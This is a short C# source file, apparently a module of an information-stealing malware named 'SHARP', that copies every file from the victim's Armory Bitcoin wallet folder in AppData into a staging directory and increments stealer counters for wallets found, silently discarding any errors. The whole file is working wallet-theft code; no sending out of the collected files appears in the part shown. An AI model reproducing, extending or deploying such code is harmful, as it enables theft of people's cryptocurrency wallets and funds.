using System;
using System.IO;

namespace SHARP
{
    class Armory
    {
        private static readonly string ArmoryDir = "\\Wallets\\Armory\\";
        public static void ArmoryStr(string directorypath)  // Works
        {
            try
            {
                foreach (FileInfo file in new DirectoryInfo(Help.AppData + "\\Armory\\").GetFiles())
                {
                    Directory.CreateDirectory(directorypath + ArmoryDir);
                    file.CopyTo(directorypath + ArmoryDir + file.Name);

                }
                Counting.armory++;
                Counting.Wallets++;
            }
            catch{
                return; }

        }
    }
}
